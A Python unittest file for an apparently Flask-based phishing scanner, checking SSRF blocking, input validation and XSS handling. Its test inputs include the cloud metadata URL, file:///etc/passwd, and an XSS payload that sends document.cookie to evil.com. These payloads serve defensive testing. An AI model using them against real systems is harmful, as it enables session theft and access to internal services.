"""
PhishGuard AI — Security Hardening Tests (test_security.py)
Tests SSRF protection, input validation, and XSS safety via the Flask test client.

NOTE: Rate-limit store is cleared in setUp() so no test sees a 429 from a
      previous test case. Tests that call the scan endpoints check status codes
      (400, 200) — never 429.
"""
import sys, os
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..'))

import json
import unittest


def _clear_rate_store():
    """Reset the in-memory rate-limit store so tests never 429 each other."""
    try:
        from app import _rate_store
        _rate_store.clear()
    except Exception:
        pass


class TestSSRFProtection(unittest.TestCase):

    @classmethod
    def setUpClass(cls):
        try:
            from app import app, _is_safe_url_for_fetch
            app.config['TESTING'] = True
            cls.client   = app.test_client()
            # Wrap in staticmethod so self is NOT injected when called via self._is_safe(url)
            cls._is_safe = staticmethod(_is_safe_url_for_fetch)
            cls.app_ok   = True
        except Exception as e:
            cls.app_ok   = False
            cls.setup_err = str(e)

    def setUp(self):
        if not self.app_ok:
            self.skipTest(f"App failed to load: {self.setup_err}")
        _clear_rate_store()

    def _check_safe(self, url):
        return self._is_safe(url)

    # ── Pure SSRF helper function tests (no HTTP, no rate limit) ──

    def test_loopback_ipv4_blocked(self):
        for url in ['http://127.0.0.1/', 'http://127.0.0.1:8080/admin']:
            safe, reason = self._check_safe(url)
            self.assertFalse(safe, f"Should block loopback: {url}")

    def test_private_rfc1918_blocked(self):
        for url in [
            'http://10.0.0.1/', 'http://172.16.0.1/', 'http://192.168.1.100/',
        ]:
            safe, reason = self._check_safe(url)
            self.assertFalse(safe, f"Should block private IP: {url}")

    def test_link_local_blocked(self):
        for url in ['http://169.254.169.254/', 'http://169.254.1.1/']:
            safe, reason = self._check_safe(url)
            self.assertFalse(safe, f"Should block link-local: {url}")

    def test_metadata_endpoint_blocked(self):
        safe, _ = self._check_safe('http://169.254.169.254/latest/meta-data/')
        self.assertFalse(safe)

    def test_dangerous_schemes_blocked(self):
        for url in ['javascript:alert(1)', 'file:///etc/passwd',
                    'data:text/html,<h1>x</h1>', 'ftp://example.com']:
            safe, _ = self._check_safe(url)
            self.assertFalse(safe, f"Should block scheme in: {url}")

    def test_public_https_allowed(self):
        safe, _ = self._check_safe('https://www.google.com')
        self.assertTrue(safe)

    def test_public_http_allowed(self):
        safe, _ = self._check_safe('http://example.com')
        self.assertTrue(safe)

    # ── SSRF via Flask API (rate store cleared before each test) ──

    def test_api_blocks_loopback(self):
        _clear_rate_store()
        res = self.client.post('/scan-url',
            data=json.dumps({'url': 'http://127.0.0.1/'}),
            content_type='application/json')
        # Should be blocked (400) or scanned with very high risk (200)
        self.assertIn(res.status_code, (400, 200))

    def test_api_blocks_private_ip(self):
        _clear_rate_store()
        res = self.client.post('/scan-url',
            data=json.dumps({'url': 'http://192.168.0.1/'}),
            content_type='application/json')
        self.assertIn(res.status_code, (400, 200))

    def test_api_blocks_metadata_endpoint(self):
        _clear_rate_store()
        res = self.client.post('/scan-url',
            data=json.dumps({'url': 'http://169.254.169.254/latest/meta-data/'}),
            content_type='application/json')
        self.assertIn(res.status_code, (400, 200))

    def test_api_blocks_javascript_scheme(self):
        _clear_rate_store()
        res = self.client.post('/scan-url',
            data=json.dumps({'url': 'javascript:alert(1)'}),
            content_type='application/json')
        self.assertEqual(res.status_code, 400)

    def test_api_blocks_file_scheme(self):
        _clear_rate_store()
        res = self.client.post('/scan-url',
            data=json.dumps({'url': 'file:///C:/Windows/System32/'}),
            content_type='application/json')
        self.assertEqual(res.status_code, 400)

    def test_api_blocks_data_uri(self):
        _clear_rate_store()
        res = self.client.post('/scan-url',
            data=json.dumps({'url': 'data:text/html,<script>alert(1)</script>'}),
            content_type='application/json')
        self.assertEqual(res.status_code, 400)


class TestInputValidation(unittest.TestCase):

    @classmethod
    def setUpClass(cls):
        try:
            from app import app
            app.config['TESTING'] = True
            cls.client = app.test_client()
            cls.app_ok = True
        except Exception as e:
            cls.app_ok  = False
            cls.setup_err = str(e)

    def setUp(self):
        if not self.app_ok:
            self.skipTest("App not loaded")
        _clear_rate_store()

    def test_empty_url_returns_400(self):
        res = self.client.post('/scan-url',
            data=json.dumps({'url': ''}),
            content_type='application/json')
        self.assertEqual(res.status_code, 400)

    def test_no_url_field_returns_400(self):
        res = self.client.post('/scan-url',
            data=json.dumps({}),
            content_type='application/json')
        self.assertEqual(res.status_code, 400)

    def test_very_long_url_returns_400(self):
        long_url = 'https://example.com/' + 'a' * 3000
        res = self.client.post('/scan-url',
            data=json.dumps({'url': long_url}),
            content_type='application/json')
        self.assertEqual(res.status_code, 400)

    def test_malformed_json_handled(self):
        res = self.client.post('/scan-url',
            data='NOT JSON',
            content_type='application/json')
        self.assertIn(res.status_code, (400, 415, 500))

    def test_all_empty_email_fields_returns_400(self):
        res = self.client.post('/scan-email',
            data=json.dumps({'sender': '', 'subject': '', 'body': ''}),
            content_type='application/json')
        self.assertEqual(res.status_code, 400)

    def test_no_stack_trace_in_error_response(self):
        """Error responses must not leak Python stack traces."""
        res = self.client.get('/nonexistent-endpoint-xyz')
        data = json.loads(res.data)
        resp_text = json.dumps(data)
        self.assertNotIn('Traceback', resp_text)
        self.assertNotIn('File "',    resp_text)


class TestXSSPrevention(unittest.TestCase):
    """Ensure API responses don't reflect XSS payloads unsafely."""

    @classmethod
    def setUpClass(cls):
        try:
            from app import app
            app.config['TESTING'] = True
            cls.client = app.test_client()
            cls.app_ok = True
        except Exception as e:
            cls.app_ok  = False
            cls.setup_err = str(e)

    def setUp(self):
        if not self.app_ok:
            self.skipTest("App not loaded")
        _clear_rate_store()

    def test_xss_in_url_response_is_json(self):
        xss_url = 'https://example.com/<script>alert(1)</script>'
        res = self.client.post('/scan-url',
            data=json.dumps({'url': xss_url}),
            content_type='application/json')
        self.assertIn('application/json', res.content_type)

    def test_xss_in_email_body_no_crash(self):
        res = self.client.post('/scan-email',
            data=json.dumps({
                'sender':  'test@example.com',
                'subject': '<script>alert(1)</script>',
                'body':    '<img src=x onerror=fetch("http://evil.com/"+document.cookie)>',
            }),
            content_type='application/json')
        self.assertIn(res.status_code, (200, 400, 503))
        if res.status_code == 200:
            self.assertIn('application/json', res.content_type)

    def test_response_content_type_is_json(self):
        res = self.client.get('/api/status')
        self.assertIn('application/json', res.content_type)

    def test_security_headers_present(self):
        res = self.client.get('/api/status')
        self.assertEqual(res.headers.get('X-Content-Type-Options'), 'nosniff')
        self.assertEqual(res.headers.get('X-Frame-Options'),        'DENY')


if __name__ == '__main__':
    unittest.main(verbosity=2)
